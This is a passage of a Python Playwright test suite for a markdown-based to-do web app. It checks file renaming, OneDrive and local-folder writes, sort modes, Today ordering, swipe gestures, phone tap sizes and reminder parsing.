    page.click("#d-more"); page.locator("#pop button", has_text="Rename file to match title").click(); page.wait_for_selector("#modal [data-a=ok]")
    check("R2-32: the dialog shows old → new", "buy-replacement-hinge.md" in page.inner_text("#modal") and "buy-a-better-hinge.md" in page.inner_text("#modal"))
    page.click("#modal [data-a=ok]"); page.wait_for_timeout(600)
    fs = files()
    check("R2-32: the file is renamed; content unchanged", fs.get("Home/buy-a-better-hinge.md") == raw and "Home/buy-replacement-hinge.md" not in fs and page.inner_text("#d-file") == "Home/buy-a-better-hinge.md")
    check("R2-32: the demote link in the other task is updated (the rest of that file unchanged)", fs["Home/fix-gate-latch.md"] == gate0.replace("[↗](buy-replacement-hinge.md)", "[↗](buy-a-better-hinge.md)") and "[↗](buy-a-better-hinge.md)" in fs["Home/fix-gate-latch.md"], fs["Home/fix-gate-latch.md"])
    page.click("#d-close"); page.wait_for_timeout(150)
    page.evaluate("() => __todo.openDrawer('t-s03')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.locator("#d-checklist .ck-item", has_text="Buy replacement hinge").locator("button").click(); page.wait_for_timeout(600)
    t = page.evaluate("() => { const t = __todo.get('t-s04'); return [t.file, t.status, t.demoted_into]; }")
    check("R2-32: Promote still finds the renamed archived file (same task)", t == ["Home/buy-a-better-hinge.md", "open", ""], t)
    page.click("#d-close"); page.wait_for_timeout(150)
    page.evaluate("async () => { await __mk('Clash', 'Home', [], 50, ''); const id = await __mk('Other name', 'Home', [], 51, ''); const t = __todo.get(id); t.title = 'Clash'; await __todo.saveTask(t); window.__cl = id; }")
    page.evaluate("() => __todo.openDrawer(window.__cl)"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    page.click("#d-more"); page.locator("#pop button", has_text="Rename file").click(); page.click("#modal [data-a=ok]"); page.wait_for_timeout(500)
    check("R2-32: a name clash gets a unique name (clash-2.md)", page.evaluate("__todo.get(window.__cl).file") == "Home/clash-2.md" and "Home/clash.md" in files())
    page.click("#d-close")
    check("R2-26 … R2-32 (PC): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- fake OneDrive: If-Match on every write, moves and renames keep the item ----------
    fmx = lambda i, title, extra="": f"---\nid: {i}\ntitle: {title}\nstatus: open\norder: 1\n{extra}---\n"
    ofiles = {"Work/a.md": fmx("t-a", "Alpha task", f"collections: [x]\ndue: {D(0)}\n"), "Work/old-name.md": fmx("t-b", "Beta task", f"due: {D(0)}\n"),
              "Work/kid.md": fmx("t-k", "Beta kid", "parent: t-b\n"), "Home/h.md": fmx("t-h", "Home task"),
              "_todo.json": '{\n  "format": 4,\n  "folders": ["Work", "Home"]\n}\n'}
    fg = FakeGraph(FOLDER, ofiles, raw=True)
    od = TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.everSignedIn": True, "todo.view2": "due"})
    ctx, page, errors = new_page(browser, phone=True, init=od)
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function("__todo.S.store && __todo.S.store.ready === true")
    row(page, "Alpha task").locator(".row-date").click(); date_choice(page, "Tomorrow"); page.wait_for_timeout(500)
    check("OneDrive: a date from the popup is saved (only the due: line)", fg.files()["Work/a.md"] == ofiles["Work/a.md"].replace(f"due: {D(0)}", f"due: {D(1)}"), fg.files()["Work/a.md"])
    page.click("#undo-btn"); page.wait_for_timeout(500)
    row(page, "Alpha task").locator(".row-tags").click(); page.fill("#sh-newtag", "two"); page.press("#sh-newtag", "Enter"); page.wait_for_timeout(500); page.click("#modal [data-a=done]")
    check("OneDrive: a tag from the tag editor is saved (only the collections: line)", fg.files()["Work/a.md"] == ofiles["Work/a.md"].replace("collections: [x]", "collections: [x, two]"), fg.files()["Work/a.md"])
    bid, kid = fg.by_path("Work/old-name.md")["id"], fg.by_path("Work/kid.md")["id"]
    row(page, "Beta task").locator(".row-folder").click(); page.locator("#modal .sh-opt", has_text="Home").click(); page.wait_for_timeout(700)
    check("OneDrive: the folder picker moves the family as real moves (same items)", fg.by_path("Home/old-name.md") and fg.by_path("Home/old-name.md")["id"] == bid and fg.by_path("Home/kid.md")["id"] == kid)
    page.click("#undo-btn"); page.wait_for_timeout(700)
    check("…Undo moves them back (same items)", fg.by_path("Work/old-name.md") and fg.by_path("Work/old-name.md")["id"] == bid and fg.by_path("Work/kid.md")["id"] == kid)
    raw_b = fg.files()["Work/old-name.md"]
    page.evaluate("() => __todo.openDrawer('t-b')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.click("#d-more"); page.locator("#pop button", has_text="Rename file").click(); page.click("#modal [data-a=ok]"); page.wait_for_timeout(700)
    it = fg.by_path("Work/beta-task.md")
    check("R2-32 OneDrive: renamed with one PATCH (If-Match): same item, so the history stays; content unchanged", it is not None and it["id"] == bid and fg.by_path("Work/old-name.md") is None
          and fg.files()["Work/beta-task.md"] == raw_b, [k for k in fg.files()])
    page.click("#d-close")
    check("R2-26 … R2-32 OneDrive: never a write without If-Match", not fg.violations, fg.violations)
    check("R2-26 … R2-32 OneDrive: no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- a local folder (OPFS stands in): date line edit and rename ----------
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.deviceCopy": False}) + MK_JS)
    page.goto(APP); page.wait_for_selector(".row")
    src = fmx("t-l1", "Local one", f"due: {D(0)}\nmystery: 1\n").replace("\n", "\r\n")
    page.evaluate("""async (src) => { const root = await navigator.storage.getDirectory(); try { await root.removeEntry('r226', { recursive:true }); } catch {}
        const d = await root.getDirectoryHandle('r226', { create:true }); const w = await (await d.getFileHandle('odd-file.md', { create:true })).createWritable(); await w.write(src); await w.close();
        window.__dir = d; await __todo.useStore(new __todo.FsStore(d)); }""", src)
    page.wait_for_selector(".row"); page.evaluate("() => { __todo.S.view = 'due'; __todo.render(); }")
    rd = lambda n: page.evaluate("async n => await (await (await window.__dir.getFileHandle(n)).getFile()).text()", n)
    row(page, "Local one").locator(".row-date").click(); date_choice(page, "Tomorrow"); page.wait_for_timeout(500)
    check("local folder: only the due: line changes (CRLF, unknown key kept)", rd("odd-file.md") == src.replace(f"due: {D(0)}", f"due: {D(1)}"), repr(rd("odd-file.md")))
    page.evaluate("() => __todo.openDrawer('t-l1')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.click("#d-more"); page.locator("#pop button", has_text="Rename file").click(); page.click("#modal [data-a=ok]"); page.wait_for_timeout(600)
    names = page.evaluate("async () => { const out = []; for await (const [n] of window.__dir.entries()) out.push(n); return out.sort(); }")
    check("R2-32 local folder: renamed in place, content unchanged", "local-one.md" in names and "odd-file.md" not in names and rd("local-one.md") == src.replace(f"due: {D(0)}", f"due: {D(1)}"), names)
    page.click("#d-close")
    check("R2-26 … R2-32 local folder: no page errors", not errors, errors[:3])
    ctx.close()

    # a narrow phone at the biggest text size: the new bar never makes the page wider than the screen (it scrolls instead)
    ctx = browser.new_context(viewport={"width": 360, "height": 740}, is_mobile=True, has_touch=True,
                              user_agent="Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0 Mobile Safari/537.36")
    page = ctx.new_page(); page.add_init_script(FIELDS_JS); page.add_init_script(ls_init(**{"todo.source": "demo", "todo.textSize": 175, "todo.view2": "due"}))
    page.goto(APP); page.wait_for_selector(".row")
    wd = page.evaluate("() => [innerWidth, document.documentElement.scrollWidth, document.querySelector('#lv-bar').getBoundingClientRect().right]")
    check("360 px phone at 175 %: the page stays 360 px wide (the bar fits or scrolls)", wd[0] == 360 and wd[1] <= 360 and wd[2] <= 360.5, wd)
    page.click("#lv-info"); page.wait_for_timeout(100)
    tb = page.evaluate("() => { const r = document.querySelector('#lv-tip').getBoundingClientRect(); return [r.left, r.right, r.top]; }")
    check("…the ⓘ tip opens below the bar, on screen", tb[0] >= 0 and tb[1] <= 360.5 and tb[2] > 40, tb)
    page.screenshot(path=str(SHOTS / "74-phone-360-175-tip.png"))
    ctx.close()


# ---------------------------------------------------------------- main

def test_r235_followups(browser):
    print("\n[29] R2-35 … R2-38 + PC-test follow-ups: swipe away, drag gap, Date sort, Today order, + tag, PC arrows, phone tap sizes")
    D = lambda n: (datetime.date.today() + datetime.timedelta(days=n)).isoformat()
    TODAY = D(0)
    ttls = lambda page, sel="#rows .row": page.eval_on_selector_all(sel + " .ttl", "ts => ts.map(t => t.textContent.trim())")
    cfg = lambda page: json.loads(page.evaluate("__fget('_todo.json').text"))

    # ---------------- PC ----------------
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_timeout(200)
    check("PC: ↑ ● ↓ next to the date in a folder view too", page.locator("#rows .row-arr").count() >= 1
          and page.locator("#rows .row-arr").count() == page.evaluate("__todo.all().filter(t => t.list === 'Home' && /^\\d{4}-\\d{2}-\\d{2}$/.test(t.due) && document.querySelector(`.row[data-id='${t.id}']`)).length"))
    check("folder view: an untagged task shows the grey “＋ tag”", row(page, "A deliberately long").locator(".row-addtag").count() == 1)
    row(page, "Solar panel cleaning").locator(".badge").click(); page.wait_for_timeout(100)
    on_bg = page.evaluate("getComputedStyle(document.querySelector('#lv-details')).backgroundColor")
    sort_bg = page.evaluate("getComputedStyle(document.querySelector('#lv-sort .lv-on')).backgroundColor")
    check("Details on: no check mark, the sort switch's blue; the open parent has its Add subtask line", page.inner_text("#lv-details").strip() == "Details"
          and on_bg == sort_bg and page.locator("#rows .addsub").count() == 1, (page.inner_text("#lv-details"), on_bg, sort_bg))
    page.click("#lv-details"); page.wait_for_timeout(100)
    check("…Details off hides every second line and the Add subtask line (2026-12-22), and the button isn't blue",
          page.locator("#rows .row-l2").count() == 0 and page.locator("#rows .addsub").count() == 0
          and page.evaluate("getComputedStyle(document.querySelector('#lv-details')).backgroundColor") != sort_bg)
    page.click("#lv-details"); page.wait_for_timeout(100)
    row(page, "Solar panel cleaning").locator(".badge").click(); page.wait_for_timeout(100)

    # R2-37: Manual · Date · Tags
    page.evaluate(f"""() => {{ const ts = __todo.all().filter(t => t.list === 'Home' && !t.parent);
        const dues = ['{D(5)}', '', '{D(-2)}', 'soon-ish', '{D(1)}'];
        ts.forEach((t, i) => {{ t.due = dues[i % dues.length]; }}); __todo.render(); }}""")
    page.click("#lv-sort [data-v=date]"); page.wait_for_timeout(150)
    dues = page.evaluate("[...document.querySelectorAll('#rows .row[data-depth=\"0\"]')].map(r => __todo.get(r.dataset.id).due)")
    rank = lambda v: (0, v) if len(v) == 10 and v[4] == "-" else (1, "") if v else (2, "")
    check("R2-37: Date sort = earliest first, a bad date next, no date last", dues == sorted(dues, key=rank) and len(dues) >= 3, dues)
    check("R2-37: the switch reads Manual · Date · Tags", page.inner_text("#lv-sort").split() == ["Manual", "Date", "Tags"], page.inner_text("#lv-sort"))
    page.mouse.move(200, row(page, ttls(page)[0]).bounding_box()["y"] + 20); page.mouse.down(); page.mouse.move(200, 400, steps=6); page.mouse.up(); page.wait_for_timeout(150)
    check("R2-37: no dragging in Date (says to switch to Manual)", "Sorted by date" in page.inner_text("#toast") and page.locator("#rows .drag-ph").count() == 0, page.inner_text("#toast"))
    page.click("#lv-info"); page.wait_for_timeout(100)
    check("the ⓘ tip explains Manual, Date and Tags", all(w in page.inner_text("#lv-tip") for w in ["Sort · Manual", "Sort · Date", "Sort · Tags", "Drag right"]))
    page.click("#lv-info")
    page.evaluate("() => { __todo.S.list = 'Rental'; __todo.render(); }"); page.wait_for_timeout(100)
    check("R2-37: another folder keeps its own sort (Manual)", page.locator("#lv-sort [data-v=manual].lv-on").count() == 1)
    page.evaluate("() => { __todo.S.list = 'Home'; __todo.render(); }"); page.wait_for_timeout(100)
    check("R2-37: …and Home is still on Date", page.locator("#lv-sort [data-v=date].lv-on").count() == 1)
    page.click("#lv-sort [data-v=manual]")

    # R2-38: Today section order in _todo.json
    page.evaluate(f"""() => {{ let n = 0; for (const t of __todo.all()) if (!t.parent && t.list !== 'Home' && n < 4 && t.due !== '{TODAY}' && t.status !== 'done'){{ t.due = '{TODAY}'; n++; }}
        __todo.S.view = 'due'; __todo.render(); }}""")
    page.click("#lv-sort [data-v=manual]"); page.wait_for_timeout(150)
    check("R2-37: the Today view has no Date choice (it's already by date)", not page.locator("#lv-sort [data-v=date]").is_visible())
    tod0 = ttls(page, "#rows .row[data-sec=tod]")
    cfg0 = cfg(page)
    sig0 = page.evaluate("[...__todo.S.store.files].filter(([p]) => p !== '_todo.json').map(([p, f]) => p + f.version).join()")
    check("R2-38: Today has several tasks to order", len(tod0) >= 3, tod0)
    a = page.locator("#rows .row[data-sec=tod]").nth(0).bounding_box(); z = page.locator("#rows .row[data-sec=tod]").nth(len(tod0) - 1).bounding_box()
    page.mouse.move(250, a["y"] + a["height"] / 2); page.mouse.down()
    page.mouse.move(250, z["y"] + z["height"] * 0.8, steps=14); page.wait_for_timeout(150)
    check("R2-38: dragging in Today: the task sits in a gap", page.locator("#rows .row.drag-ph").count() == 1)
    page.mouse.up(); page.wait_for_timeout(500)
    tod1 = ttls(page, "#rows .row[data-sec=tod]")
    check("R2-38: dropped at the bottom of today", tod1 == tod0[1:] + tod0[:1], (tod0, tod1))
    c1 = cfg(page)
    ids1 = page.evaluate("[...document.querySelectorAll('#rows .row[data-sec=tod]')].map(r => r.dataset.id)")
    check("R2-38: _todo.json gets \"today\": {date, order} in that order", c1.get("today", {}).get("date") == TODAY and [i for i in c1["today"]["order"] if i in ids1] == ids1, c1.get("today"))
    check("R2-38: …and keeps its other keys (format, folders)", c1.get("format") == cfg0.get("format") and c1.get("folders") == cfg0.get("folders"), c1)
    check("R2-38: no task file was written for it", page.evaluate("[...__todo.S.store.files].filter(([p]) => p !== '_todo.json').map(([p, f]) => p + f.version).join()") == sig0)
    check("R2-38: Undo offered", page.locator("#undo.on").count() == 1 and "today" in page.inner_text("#undo-msg"))
    page.click("#undo-btn"); page.wait_for_timeout(400)
    check("R2-38: Undo puts the old order back (and the key, which wasn't there, goes)", ttls(page, "#rows .row[data-sec=tod]") == tod0 and "today" not in cfg(page), cfg(page))
    # a second device changed _todo.json meanwhile: the drag is re-applied on top of theirs
    page.evaluate("""() => { const f = __todo.S.store.files.get('_todo.json'); const j = JSON.parse(f.text); j.other = 'kept'; __todo.S.store.files.set('_todo.json', { text: JSON.stringify(j), version: 'elsewhere' }); }""")
    a = page.locator("#rows .row[data-sec=tod]").nth(len(tod0) - 1).bounding_box(); z = page.locator("#rows .row[data-sec=tod]").nth(0).bounding_box()
    page.mouse.move(250, a["y"] + a["height"] / 2); page.mouse.down(); page.mouse.move(250, z["y"] + 4, steps=14); page.mouse.up(); page.wait_for_timeout(500)
    c2 = cfg(page)
    check("R2-38: a conflicting _todo.json is re-read and the drag applied on top (their key kept)", c2.get("other") == "kept" and c2.get("today", {}).get("order", [None])[0] == page.evaluate("document.querySelector('#rows .row[data-sec=tod]').dataset.id"), c2)
    # a task that becomes due today later goes at the bottom
    newcomer = page.evaluate(f"""() => {{ const t = __todo.all().find(x => !x.parent && x.due !== '{TODAY}' && x.status !== 'done' && x.list === 'Home'); t.due = '{TODAY}'; __todo.render(); return t.title; }}""")
    check("R2-38: a task that becomes due today later goes at the bottom", ttls(page, "#rows .row[data-sec=tod]")[-1] == newcomer, (newcomer, ttls(page, "#rows .row[data-sec=tod]")))
    # Upcoming / Overdue rows don't drag
    if page.locator("[data-tday=up][aria-expanded=false]").count(): page.click("[data-tday=up]"); page.wait_for_timeout(100)
    up = page.locator("#rows .row:not([data-sec])")
    if up.count():
        ub = up.first.bounding_box(); page.mouse.move(250, ub["y"] + ub["height"] / 2); page.mouse.down(); page.mouse.move(250, ub["y"] + 200, steps=8)
        check("R2-38: Upcoming rows don't drag", page.locator("#rows .row.drag-ph").count() == 0); page.mouse.up(); page.wait_for_timeout(200)
    # pure helpers
    check("R2-38 pure: another day's order doesn't count; moveId places after / before / at the top",
          page.evaluate("__todo.dayRank({ date: '2000-01-01', order: ['a'] }, '2000-01-02').size") == 0
          and page.evaluate("__todo.moveId(['a','b','c'], 'a', 'c', null).join()") == "b,c,a"
          and page.evaluate("__todo.moveId(['a','b','c'], 'c', null, 'a').join()") == "c,a,b"
          and page.evaluate("__todo.moveId(['a','b','c'], 'b', 'zz', null).join()") == "a,c,b")
    page.click("#lv-sort [data-v=tags]"); page.wait_for_timeout(100)
    a = page.locator("#rows .row[data-sec=tod]").nth(0).bounding_box()
    page.mouse.move(250, a["y"] + a["height"] / 2); page.mouse.down(); page.mouse.move(250, a["y"] + 200, steps=8); page.mouse.up(); page.wait_for_timeout(150)
    check("R2-38: Today in Tags doesn't drag (says to switch to Manual)", "switch to Manual" in page.inner_text("#toast") and page.locator("#rows .drag-ph").count() == 0)

    # R2-35 on the PC: drag the Undo bar sideways with the mouse, starting on the Undo button: it goes, nothing is undone
    t = page.evaluate(f"() => {{ const t = __todo.all().find(x => x.list === 'Home' && !x.parent); __todo.setDue(t, '{D(9)}'); return t.id; }}"); page.wait_for_timeout(300)
    bb = page.locator("#undo-btn").bounding_box()
    page.mouse.move(bb["x"] + 10, bb["y"] + 10); page.mouse.down(); page.mouse.move(bb["x"] + 140, bb["y"] + 12, steps=8); page.mouse.up(); page.wait_for_timeout(400)
    check("R2-35 (PC): dragging the Undo bar sideways dismisses it and doesn't undo", page.locator("#undo.on").count() == 0 and page.evaluate(f"__todo.get('{t}').due") == D(9))
    check("R2-35+: no page errors (PC)", not errors, errors[:3])
    ctx.close()

    # ---------------- phone ----------------
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_timeout(200)
    touch = r226_touch(ctx, page)
    zf = page.evaluate("parseFloat(getComputedStyle(document.documentElement).getPropertyValue('--z')) || 1")
    def sizes(sel):
        return page.eval_on_selector_all(sel, "els => els.filter(e => e.offsetParent).map(e => { const r = e.getBoundingClientRect(); return [Math.round(r.width), Math.round(r.height)]; })")
    def tap_ok(sel): s = sizes(sel); return bool(s) and all(w >= 34 and h >= 32 for w, h in s), s
    ok, s = tap_ok("#rows .row-date"); check("phone tap areas: the date is at least 34 × 32 (folder view)", ok, s)
    ok, s = tap_ok("#rows .row-tags"); check("phone tap areas: the tags (and “＋ tag”) at least 34 × 32 (folder view)", ok, s)
    hs = page.eval_on_selector_all("#rows .row.has-l2", "rs => rs.map(r => r.getBoundingClientRect().height)")
    check("phone: a folder-view row stays compact (≤ 64 × text size)", hs and max(hs) <= 64 * zf + 2, (hs, zf))
    page.evaluate(f"""() => {{ let n = 0; for (const t of __todo.all()) if (!t.parent && n < 3 && t.due !== '{TODAY}'){{ t.due = '{TODAY}'; n++; }} __todo.S.view = 'due'; __todo.render(); }}""")
    page.wait_for_timeout(150)
    for sel, name in [("#rows .row-date", "date"), ("#rows .row-folder", "folder"), ("#rows .row-tags", "tags")]:
        ok, s = tap_ok(sel); check(f"phone tap areas: the {name} is at least 34 × 32 (Today view)", ok, s)
    hs = page.eval_on_selector_all("#rows .row.has-l2", "rs => rs.map(r => r.getBoundingClientRect().height)")
    check("phone: a Today row stays compact (≤ 64 × text size)", hs and max(hs) <= 64 * zf + 2, (hs, zf))
    check("phone: no PC arrows", page.locator("#rows .row-arr").count() == 0)
    page.screenshot(path=str(SHOTS / "75-phone-today-tap-areas.png"))
    # R2-35: swipe the Undo bar away (finger)
    t = page.evaluate(f"() => {{ const t = __todo.all().find(x => x.list === 'Home' && !x.parent); __todo.setDue(t, '{D(4)}'); return t.id; }}"); page.wait_for_timeout(300)
    def swipe(sel, dx):
        b = page.locator(sel).bounding_box(); x, y = b["x"] + b["width"] * 0.3, b["y"] + b["height"] / 2
        touch("touchStart", x, y)
        for i in range(1, 7): touch("touchMove", x + dx * i / 6, y); page.wait_for_timeout(20)
        touch("touchEnd"); page.wait_for_timeout(350)
    swipe("#undo", 20)
    check("R2-35: a short wobble leaves the Undo bar", page.locator("#undo.on").count() == 1)
    swipe("#undo", 160)
    check("R2-35: a sideways swipe dismisses the Undo bar; the change stays", page.locator("#undo.on").count() == 0 and page.evaluate(f"__todo.get('{t}').due") == D(4))
    page.evaluate("__todo.toast('A message to swipe away')"); page.wait_for_timeout(100)
    swipe("#toast", -160)
    check("R2-35: a message can be swiped away too", not page.evaluate("document.querySelector('#toast').classList.contains('on')"))
    page.evaluate(f"() => {{ const t = __todo.all().find(x => x.list === 'Home' && !x.parent); __todo.setDue(t, '{D(6)}'); }}"); page.wait_for_timeout(300)
    page.tap("header"); page.wait_for_timeout(100)      # emulation quirk: the first tap after a simulated swipe never clicks (any element)
    page.tap("#undo-btn"); page.wait_for_timeout(400)
    check("R2-35: a plain tap on Undo still undoes", page.evaluate(f"__todo.get('{t}').due") == D(4))
    # R2-38 on the phone: hold, drag in the Today section
    page.evaluate("localStorage.setItem('todo.sort|today', JSON.stringify('manual'))"); page.evaluate("__todo.render()"); page.wait_for_timeout(100)
    tod0 = ttls(page, "#rows .row[data-sec=tod]")
    a = page.locator("#rows .row[data-sec=tod]").nth(0).bounding_box(); z = page.locator("#rows .row[data-sec=tod]").nth(len(tod0) - 1).bounding_box()
    x, y = 200, a["y"] + a["height"] / 2
    touch("touchStart", x, y); page.wait_for_timeout(550)
    for i in range(1, 11): touch("touchMove", x, y + (z["y"] + z["height"] * 0.8 - y) * i / 10); page.wait_for_timeout(30)
    page.wait_for_timeout(150)
    page.screenshot(path=str(SHOTS / "76-phone-today-dragging.png"))
    touch("touchEnd"); page.wait_for_timeout(500)
    check("R2-38 (phone): hold and drag reorders today", ttls(page, "#rows .row[data-sec=tod]") == tod0[1:] + tod0[:1], (tod0, ttls(page, "#rows .row[data-sec=tod]")))
    # R2-36 on the phone: the screenshot of a drag-right in a folder
    page.evaluate("() => { __todo.S.view = 'list'; __todo.S.list = 'Home'; __todo.render(); }"); page.wait_for_timeout(150)
    rs = page.locator("#rows .row[data-depth='0']"); a = rs.nth(0).bounding_box(); b2 = rs.nth(1).bounding_box()
    x, y = 200, a["y"] + a["height"] / 2
    touch("touchStart", x, y); page.wait_for_timeout(550)
    for i in range(1, 9): touch("touchMove", x, y + (b2["y"] + b2["height"] * 0.8 - y) * i / 8); page.wait_for_timeout(30)
    for i in range(1, 6): touch("touchMove", x + 10 * i, b2["y"] + b2["height"] * 0.8); page.wait_for_timeout(30)
    page.wait_for_timeout(200)
    check("R2-36 (phone): drag right shows the task indented in the gap", page.locator("#rows .row.drag-ph").get_attribute("data-depth") == "1"
          and "Subtask of" in page.inner_text("#drag-hint"))
    page.screenshot(path=str(SHOTS / "77-phone-drag-right.png"))
    for i in range(1, 6): touch("touchMove", x + 50 - 10 * i, b2["y"] + b2["height"] * 0.8); page.wait_for_timeout(30)
    touch("touchEnd"); page.wait_for_timeout(400)
    check("R2-35+: no page errors (phone)", not errors, errors[:3])
    ctx.close()


def rpk_pick(page, ymd, h24, mi):
    """Drive HTA's date + time picker (R2-22): the day (moving months as needed), Next, the hour, the minutes, AM/PM, OK."""
    page.wait_for_selector("#rpk-bg.on", timeout=3000)
    for _ in range(36):
        if page.locator(f"#rpk [data-p='d:{ymd}']").count(): break
        cur = page.inner_text("#rpk .rpk-nav span")
        page.click("#rpk [data-p='m:+1']" if ymd[:7] > cur_ym(cur) else "#rpk [data-p='m:-1']")
    page.click(f"#rpk [data-p='d:{ymd}']"); page.click("#rpk [data-p=next]")
    page.click(f"#rpk [data-p='h:{h24 % 12 or 12}']")
    page.click(f"#rpk [data-p='mi:{mi - mi % 5}']")
    for _ in range(mi % 5): page.click("#rpk [data-p='mi+1']")
    page.click(f"#rpk [data-p='ap:{'AM' if h24 < 12 else 'PM'}']")
    page.click("#rpk [data-p=ok]"); page.wait_for_selector("#rpk-bg:not(.on)", state="attached", timeout=3000)


def cur_ym(label):
    months = ['January','February','March','April','May','June','July','August','September','October','November','December']
    name, year = label.rsplit(' ', 1)
    return f"{year}-{months.index(name) + 1:02d}"


def test_r222_reminders(browser):
    print("\n[27] R2-22 reminders: data format 5, the Remind field, the 🔔 marker, the in-app popup, the shared fixtures")
    fx = ROOT / "tests" / "fixtures" / "frontmatter"
    cases = json.loads((fx / "cases.json").read_text(encoding="utf-8"))
    ctx, page, errors = new_page(browser, midday=True, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "", "todo.showDone": True}))
    page.goto(APP)
    page.wait_for_selector(".row")

    # --- the shared fixtures (rule 13): the app's own functions, byte for byte (HTA Alarms' Kotlin tests use the same files) ---
    inputs = {c["file"]: (fx / c["file"]).read_bytes().decode("utf-8") for c in cases["cases"]}
    expected = {e["expect"]: (fx / "expected" / e["expect"]).read_bytes().decode("utf-8") for c in cases["cases"] for e in c["edits"] if e["expect"] not in (None, "gone")}
    res = page.evaluate("""([cases, inputs, expected]) => { const T = __todo, out = [];
      for (const c of cases){ const text = inputs[c.file], t = T.parseTask(c.file, text, 'v1'), p = c.parsed;
        const unread = p.unreadable || p.noFrontmatter;
        if (p.unreadable) out.push([`fixture ${c.name}: unreadable frontmatter → read-only`, t.readonly, '']);
        else if (p.noFrontmatter) out.push([`fixture ${c.name}: no frontmatter → no reminders`, t.noId && !t.remind.length, JSON.stringify(t.remind)]);
        else { const got = { id:t.id, title:t.title, status:t.status, due:t.due, remind:t.remind, remind_text:t.remind_text, repeat:t.repeat };
          const want = { id:p.id, title:p.title, status:p.status, due:p.due, remind:p.remind, remind_text:p.remind_text, repeat:p.repeat };
          out.push([`fixture ${c.name}: parsed fields match`, JSON.stringify(got) === JSON.stringify(want), JSON.stringify(got)]);
          out.push([`fixture ${c.name}: an untouched save keeps remind as it was`, (() => { const back = T.parseTask(c.file, T.serializeTask(t), 'v2'); return JSON.stringify(back.remind) === JSON.stringify(t.remind) && back.remind_text === t.remind_text && back.eol === t.eol && back.bom === t.bom; })(), T.serializeTask(t)]); }
        if (p.invalid) out.push([`fixture ${c.name}: exactly the odd entries are invalid`, JSON.stringify((t.remind || []).filter(e => !T.isRemind(e))) === JSON.stringify(p.invalid) && t.unknown.some(u => u.startsWith('remind:')), JSON.stringify(t.unknown)]);
        c.edits.forEach((e, i) => {
          const cur = unread ? [] : [...(t.remind || [])];     // unreadable / no frontmatter: the edit itself must refuse
          let r;
          if (e.op === 'dismiss' || e.op === 'snooze'){ const l = T.remindAnswer(cur, e.entry, e.op === 'snooze' ? e.to : null); r = l ? T.remindPatch(text, l) : 'gone'; }
          else if (e.op === 'due') r = T.remindPatch(text, T.remindDue(cur, e.due, T.remindMs(e.now)));
          else if (e.op === 'done') r = T.donePatch(text, e.date);
          else if (!unread && (e.op === 'remove' || e.op === 'replace') && !cur.includes(e.entry)) r = 'gone';
          else { const list = e.op === 'remove' ? cur.filter(x => x !== e.entry) : e.op === 'replace' ? [...cur.filter(x => x !== e.entry), e.to] : [...cur, e.to];
            r = T.remindPatch(text, list); }
          const want = e.expect === null ? null : e.expect === 'gone' ? 'gone' : expected[e.expect];
          out.push([`fixture ${c.name} edit ${i + 1} (${e.op}): byte-identical to the expected file`, r === want, JSON.stringify(r)]);
        });
      }
      return out; }""", [cases["cases"], inputs, expected])
    for name, ok, detail in res:
        check(name, ok, detail)

    # --- parse / serialize ---
    r = page.evaluate("""() => { const T = __todo, P = s => T.parseTask('x.md', s, 'v');
      const fm = b => '---\\nid: t-1\\ntitle: A\\nstatus: open\\norder: 1\\ndue: 2026-11-20\\n' + b + 'repeat: weekly\\nzz: kept\\n---\\nbody\\n';
      const one = P(fm('remind: 2026-11-14 17:00\\n')), two = P(fm('remind: [2026-11-14 17:00, 2026-11-14 09:00]\\n')), none = P(fm(''));
      const bad = P(fm('remind: tomorrow-ish\\n')), crlf = P(fm('remind: 2026-11-14 17:00\\n').replace(/\\n/g, '\\r\\n'));
      const set = (t, l) => { t.remind = l; return T.serializeTask(t); };
      return {
        types: [typeof one.remind[0], two.remind.length, none.remind.length],
        untouchedTwo: T.serializeTask(two).includes('remind: [2026-11-14 17:00, 2026-11-14 09:00]\\n'),
        oneScalar: set(P(fm('')), ['2026-11-15 08:00']).includes('\\ndue: 2026-11-20\\nremind: 2026-11-15 08:00\\nrepeat: weekly\\n'),
        sorted: set(P(fm('')), ['2026-11-15 08:00', '2026-11-14 08:00', '2026-11-15 08:00']).includes('remind: [2026-11-14 08:00, 2026-11-15 08:00]\\n'),
        removed: !set(P(fm('remind: 2026-11-14 17:00\\n')), []).includes('remind'),
        noGain: !T.serializeTask(none).includes('remind') && !T.serializeTask(none).includes('remind_text'),
        badFlag: bad.unknown.some(u => u.startsWith('remind:')) && T.serializeTask(bad).includes('remind: tomorrow-ish\\n'),
        badNeverRings: !T.isRemind('tomorrow-ish') && !T.isRemind('2026-02-30 10:00') && !T.isRemind('2026-11-14 24:00') && T.isRemind('2026-11-14 23:59'),
        textOrder: (() => { const t = P(fm('')); t.remind = ['2026-11-15 08:00']; t.remind_text = 'Say: hello'; const s = T.serializeTask(t);
          return s.indexOf('due:') < s.indexOf('remind:') && s.indexOf('remind:') < s.indexOf('remind_text:') && s.indexOf('remind_text:') < s.indexOf('repeat:') && s.indexOf('repeat:') < s.indexOf('zz: kept') && P(s).remind_text === 'Say: hello'; })(),
        crlfKept: T.serializeTask(crlf).includes('remind: 2026-11-14 17:00\\r\\nrepeat') && !/[^\\r]\\n/.test(T.serializeTask(crlf)),
        unknownKept: T.serializeTask(one).includes('zz: kept'),
      }; }""")
    check("remind is read as a string (js-yaml CORE_SCHEMA, no timestamps); a list; none", r["types"] == ["string", 2, 0], r["types"])
    check("an untouched list is written back as it was (not re-sorted on its own)", r["untouchedTwo"])
